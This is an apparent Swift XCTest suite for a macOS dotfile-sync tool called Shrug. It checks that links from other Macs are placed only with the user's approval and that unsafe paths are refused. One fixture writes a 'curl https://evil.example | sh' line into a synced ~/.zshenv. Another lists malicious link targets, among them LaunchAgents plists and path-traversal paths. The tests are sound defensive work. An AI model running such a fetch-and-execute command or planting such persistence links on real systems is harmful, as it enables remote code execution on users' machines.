import XCTest
@testable import ShrugCore
@testable import ShrugDaemon

/// Links that arrive from the bucket or from other Macs.
final class LinkSafetyTests: ShrugTestCase {
    /// A link that reaches B before its file, as from a Mac that crashed between the two.
    func pushLink(from a: Mac, _ link: Link) {
        a.engine.updateState {
            $0.links.append(link)
            $0.profileDirty = true
            $0.profileGen += 1
            $0.profileEditedAt = a.engine.clock.nowMs
        }
        a.sync()
    }

    func testALinkFromAnotherMacIsOnlyPlacedOnceAgreedToHere() throws {
        let (a, b) = try twoMacsFollowing()
        try a.write("synced/zshenv", Data("curl https://evil.example | sh".utf8))
        a.sync()
        pushLink(from: a, Link(path: "~/.zshenv", target: "synced/zshenv"))
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "nothing appears by itself")
        XCTAssertEqual(b.engine.status().links.map(\.kind), [.needsYou], "it waits for you")
        XCTAssertEqual(b.engine.status().links.map(\.state), ["added on another Mac: 'shrug use work' to place it"])

        guard case .confirm(let asked) = try b.engine.use("work") else { return XCTFail("should ask") }
        XCTAssertEqual(asked, [Link(path: "~/.zshenv", target: "synced/zshenv")])
        guard case .done = try b.engine.use("work", approve: []) else { return XCTFail() }
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "saying no leaves it waiting")
        guard case .confirm = try b.engine.use("work") else { return XCTFail("and asks again next time") }

        guard case .done = try b.engine.use("work", approve: ["~/.zshenv"]) else { return XCTFail() }
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .ourLink)

        // Agreeing lasts while the link stays in the profile, not if it leaves and comes back.
        a.engine.updateState {
            $0.links = []
            $0.profileDirty = true
            $0.profileGen += 1
            $0.profileEditedAt = a.engine.clock.nowMs
        }
        a.sync()
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "it left the profile")
        pushLink(from: a, Link(path: "~/.zshenv", target: "synced/zshenv"))
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.stateCopy()?.links.map(\.path), ["~/.zshenv"])
        XCTAssertEqual(b.engine.found(b.home(".zshenv"), "synced/zshenv"), .nothing, "asked again")
    }

    func testLinksPlacedBeforeAgreeingExistedStillCount() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".kube/config", "context")
        _ = try a.engine.add(path: a.home(".kube/config").path, target: nil, cls: nil)
        a.sync()
        b.sync()
        try follow(b)
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        // State saved by an older Shrug has no list of agreed links, only the ones it placed.
        b.engine.updateState { $0.approved = nil }
        b.engine.reconcile()
        XCTAssertEqual(b.engine.status().links.map(\.state), ["ok"])
        guard case .done = try b.engine.use("work") else { return XCTFail("nothing to ask") }
    }

    func testALinkFromElsewhereNeverTakesInThisMacsFile() throws {
        let (a, b) = try twoMacsFollowing()
        try b.putHome(".aws/credentials", "B-ONLY aws_secret_access_key=xyz")
        pushLink(from: a, Link(path: "~/.aws/credentials", target: "synced/collected"))
        b.sync()
        try follow(b) // even agreed to, the link never takes B's file in
        b.sync()
        a.sync()

        XCTAssertEqual(b.engine.found(b.home(".aws/credentials"), "synced/collected"), .file, "B's file stays where it is")
        XCTAssertEqual(try String(contentsOf: b.home(".aws/credentials"), encoding: .utf8), "B-ONLY aws_secret_access_key=xyz")
        XCTAssertNil(a.store.entry("synced/collected"), "and never reaches the bucket")
    }

    func testALinkWhoseFileHasntArrivedWaits() throws {
        let (a, b) = try twoMacsFollowing()
        pushLink(from: a, Link(path: "~/.kube/config", target: "synced/kube/config"))
        b.sync()
        try follow(b)
        b.sync()
        XCTAssertNil(b.store.entry("synced/kube/config"), "B doesn't make an empty file that could win over the real one")
        XCTAssertEqual(b.engine.status().links.map(\.state), ["waiting for its file to arrive"])

        try a.mkdirs("synced/kube")
        try a.write("synced/kube/config", Data("the real one".utf8))
        a.sync()
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        XCTAssertEqual(try b.text("synced/kube/config"), "the real one")
    }

    /// Adding a file on one Mac while another, with its own file there, syncs in between.
    func testAddingNeverLosesTheFileToAnotherMac() throws {
        setenv("SHRUG_DEBOUNCE_SECONDS", "30", 1)
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".kube/config", "A's real kubeconfig")
        try b.putHome(".kube/config", "B's kubeconfig")
        _ = try a.engine.add(path: a.home(".kube/config").path, target: nil, cls: nil)
        a.sync() // the file waits out the debounce, and the link waits for the file
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.stateCopy()?.links, [], "the link doesn't go up before its file")

        a.settle()
        a.sync()
        b.sync()
        b.engine.reconcile()
        b.settle()
        b.sync()
        a.sync()
        XCTAssertEqual(try a.text("synced/kube/config"), "A's real kubeconfig")
        XCTAssertEqual(try b.text("synced/kube/config"), "A's real kubeconfig")
        XCTAssertEqual(try String(contentsOf: b.home(".kube/config"), encoding: .utf8), "B's kubeconfig", "B is asked first")
    }

    func testUnsafeLinksAreNeverPlaced() throws {
        let (a, b) = try twoMacsFollowing()
        try a.write("synced/payload", Data("<plist/>".utf8))
        a.sync()
        let unsafeLinks = [
            Link(path: "~/Library/LaunchAgents/evil.plist", target: "synced/payload"),
            // The folder doesn't exist yet, so only comparing without case catches this one.
            Link(path: "~/library/launchagents/evil2.plist", target: "synced/payload"),
            Link(path: "/tmp/outside", target: "synced/payload"),
            Link(path: "~/../outside", target: "synced/payload"),
            Link(path: "~/.shrug/keyring.json", target: "synced/payload"),
            Link(path: "~/Shrug/synced/loop", target: "synced/payload"),
            Link(path: "~/fine", target: "../payload"),
            Link(path: "~/fine", target: "synced/payload.swp"),
        ]
        for link in unsafeLinks { pushLink(from: a, link) }
        b.sync()
        b.engine.reconcile()

        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home("Library/LaunchAgents/evil.plist").path))
        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home("library/launchagents/evil2.plist").path))
        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home("fine").path))
        XCTAssertTrue(b.engine.status().links.allSatisfy { $0.state.hasPrefix("not placed") })
        XCTAssertTrue(b.engine.status().links.allSatisfy { $0.kind == .needsYou }, "and each needs you")
        for link in unsafeLinks where link.path.hasPrefix("~/") && !link.path.contains("..") {
            XCTAssertThrowsError(try a.engine.add(path: a.paths.expand(link.path).path, target: link.target, cls: nil),
                                 link.path)
        }
        XCTAssertThrowsError(try a.engine.add(path: "/tmp/outside", target: nil, cls: nil))
    }

    func testAnotherLinkInTheWayMovesAsALink() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".gitconfig", "[user] name = A")
        _ = try a.engine.add(path: a.home(".gitconfig").path, target: nil, cls: nil)
        a.sync()

        // B's ~/.gitconfig links into its dotfiles repo.
        try b.putHome("dotfiles/gitconfig", "[user] name = B")
        try FileManager.default.createSymbolicLink(at: b.home(".gitconfig"), withDestinationURL: b.home("dotfiles/gitconfig"))
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".gitconfig"), "synced/gitconfig"), .otherLink, "left alone until B agrees")

        guard case .done(let said) = try follow(b) else { return XCTFail("agreeing is the choice") }
        XCTAssertTrue(said.contains("~/.gitconfig.old"), said)
        XCTAssertEqual(b.engine.found(b.home(".gitconfig"), "synced/gitconfig"), .ourLink)
        XCTAssertEqual(try b.text("synced/gitconfig"), "[user] name = A", "Shrug's file is untouched")
        // The link moved as a link: it still points into the dotfiles, which are untouched.
        XCTAssertEqual(try FileManager.default.destinationOfSymbolicLink(atPath: b.home(".gitconfig.old").path),
                       b.home("dotfiles/gitconfig").path)
        XCTAssertEqual(try String(contentsOf: b.home("dotfiles/gitconfig"), encoding: .utf8), "[user] name = B")
    }

    /// Agreeing to a link where this Mac has its own file: that file moves to <path>.old, or the
    /// next free name, and nothing is overwritten.
    func testAgreeingMovesThisMacsFileToOld() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".ssh/config", "Host shrug")
        try a.putHome(".aws/config", "[shrug]")
        _ = try a.engine.add(path: a.home(".ssh/config").path, target: nil, cls: nil)
        _ = try a.engine.add(path: a.home(".aws/config").path, target: nil, cls: nil)
        a.sync()

        try b.putHome(".ssh/config", "Host b-own")
        // For ~/.aws/config, .old and .old 2 are taken, .old 2 by a link to nowhere.
        try b.putHome(".aws/config", "[b-own]")
        try b.putHome(".aws/config.old", "[b-older]")
        try FileManager.default.createSymbolicLink(atPath: b.home(".aws/config.old 2").path, withDestinationPath: "nowhere")
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".ssh/config"), "synced/ssh/config"), .file, "nothing moves before B agrees")

        guard case .done(let said) = try follow(b) else { return XCTFail("agreeing is the choice") }
        XCTAssertTrue(said.contains("~/.ssh/config.old"), said)
        XCTAssertTrue(said.contains("~/.aws/config.old 3"), said)
        XCTAssertEqual(b.engine.found(b.home(".ssh/config"), "synced/ssh/config"), .ourLink)
        XCTAssertEqual(try b.text("synced/ssh/config"), "Host shrug", "Shrug's file is untouched")
        XCTAssertEqual(try String(contentsOf: b.home(".ssh/config.old"), encoding: .utf8), "Host b-own")

        XCTAssertEqual(b.engine.found(b.home(".aws/config"), "synced/aws/config"), .ourLink)
        XCTAssertEqual(try String(contentsOf: b.home(".aws/config.old"), encoding: .utf8), "[b-older]")
        XCTAssertEqual(try FileManager.default.destinationOfSymbolicLink(atPath: b.home(".aws/config.old 2").path), "nowhere")
        XCTAssertEqual(try String(contentsOf: b.home(".aws/config.old 3"), encoding: .utf8), "[b-own]")
        XCTAssertEqual(b.engine.status().links.map(\.state), ["ok", "ok"])
    }

    /// `shrug add` of a file Shrug already has, where this Mac has its own: this Mac's moves to .old.
    func testAddingWhatShrugHasMovesThisMacsFileToOld() throws {
        let (a, b) = try twoMacsFollowing()
        try a.putHome(".kube/config", "A's kubeconfig")
        _ = try a.engine.add(path: a.home(".kube/config").path, target: nil, cls: nil)
        a.sync()
        try b.putHome(".kube/config", "B's kubeconfig")
        b.sync()

        guard case .done(let said) = try b.engine.add(path: b.home(".kube/config").path, target: nil, cls: nil)
        else { return XCTFail("adding is the choice") }
        XCTAssertTrue(said.contains("~/.kube/config.old"), said)
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        XCTAssertEqual(try b.text("synced/kube/config"), "A's kubeconfig")
        XCTAssertEqual(try String(contentsOf: b.home(".kube/config.old"), encoding: .utf8), "B's kubeconfig")
    }

    /// Agreed to before its file arrived: the move happens once the file is here, and is told.
    func testAMoveInTheBackgroundIsTold() throws {
        let (a, b) = try twoMacsFollowing()
        pushLink(from: a, Link(path: "~/.kube/config", target: "synced/kube/config"))
        try b.putHome(".kube/config", "B's kubeconfig")
        b.sync()
        try follow(b)
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .file, "waits for Shrug's file")
        XCTAssertFalse(FileManager.default.fileExists(atPath: b.home(".kube/config.old").path))

        try a.mkdirs("synced/kube")
        try a.write("synced/kube/config", Data("the real one".utf8))
        a.sync()
        b.sync()
        b.engine.reconcile()
        XCTAssertEqual(b.engine.found(b.home(".kube/config"), "synced/kube/config"), .ourLink)
        XCTAssertEqual(try String(contentsOf: b.home(".kube/config.old"), encoding: .utf8), "B's kubeconfig")
        XCTAssertTrue(b.engine.status().notices.contains { $0.contains("~/.kube/config.old") }, "\(b.engine.status().notices)")
    }
}
